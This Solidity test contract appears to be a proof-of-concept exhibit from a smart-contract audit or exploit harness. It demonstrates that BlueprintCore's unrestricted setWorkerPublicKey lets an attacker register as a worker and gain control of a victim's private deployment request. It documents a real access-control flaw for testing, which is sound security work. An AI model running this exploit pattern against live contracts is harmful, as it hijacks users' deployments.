// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_467_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        bytes memory fakeKey = hex"deadbeef";
        string memory base64Proposal = "encrypted-proposal";
        string memory serverURL = "https://example.com";
        bytes32 victimProjectId = keccak256("victim-private-project");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        // Attacker registers a fake worker public key without authorization.
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(fakeKey);

        // Harness bypass measurement for the unrestricted registration.
        vm.prank(attacker);
        bool ok = _bypass(
            "unrestrictedSetWorkerPublicKey",
            address(blueprint),
            abi.encodeCall(BlueprintCore.setWorkerPublicKey, (fakeKey))
        );
        assertTrue(ok, "attacker could not register worker key");

        // Verify attacker is in the worker list and key is retrievable.
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) {
                found = true;
                break;
            }
        }
        assertTrue(found, "attacker not in worker list");
        assertEq(blueprint.getWorkerPublicKey(attacker), fakeKey, "fake key not stored");

        // Victim selects attacker as private worker and creates a private deployment request.
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            victimProjectId, base64Proposal, attacker, serverURL
        );

        // Attacker is assigned as worker with Pickup status, controlling deployment.
        (BlueprintCore.Status status, address deployWorkerAddr) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request not assigned");
        assertEq(deployWorkerAddr, attacker, "attacker not deploy worker");

        // No ERC20 payment was required on this private deployment path.
        assertEq(mockToken.balanceOf(victim), 0, "unexpected payment");
    }
}
